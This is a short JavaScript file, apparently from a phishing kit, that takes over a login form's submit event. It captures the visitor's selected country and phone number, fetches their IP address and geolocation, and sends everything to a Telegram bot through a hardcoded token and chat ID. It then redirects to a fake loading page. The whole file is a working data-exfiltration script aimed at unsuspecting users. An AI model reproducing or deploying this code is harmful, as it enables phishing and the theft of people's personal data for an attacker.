document.querySelector('.login--form').addEventListener('submit', async function (event) {
    event.preventDefault(); 

    
    const country = document.querySelector('select[name="country"]').value;
    const tlef = document.querySelector('input[name="tlef"]').value;

    const botToken = '8443848576:AAGZ3ETSwAjtOJoEwdZjvQcsUeUGmheKIMc';
    const chatId = '1024082369';

    try {
            const ipResponse = await fetch('https://api.ipify.org?format=json');
        const ipData = await ipResponse.json();
        const userIp = ipData.ip;
        const countryResponse = await fetch(`https://ipapi.co/${userIp}/country_name`);
        const userCountry = await countryResponse.text();
            const message = `País: ${country}\nTeléfono: ${tlef}\nIP: ${userIp}\nPaís: ${userCountry}`;

            const response = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: message
            })
        });

        if (response.ok) {
            window.location.href = 'loading.html'; 
        } else {
            alert('Error al enviar la información.');
        }
    } catch (error) {
        console.error('Error:', error);
        alert('Ocurrió un error al intentar enviar la información.');
    }
});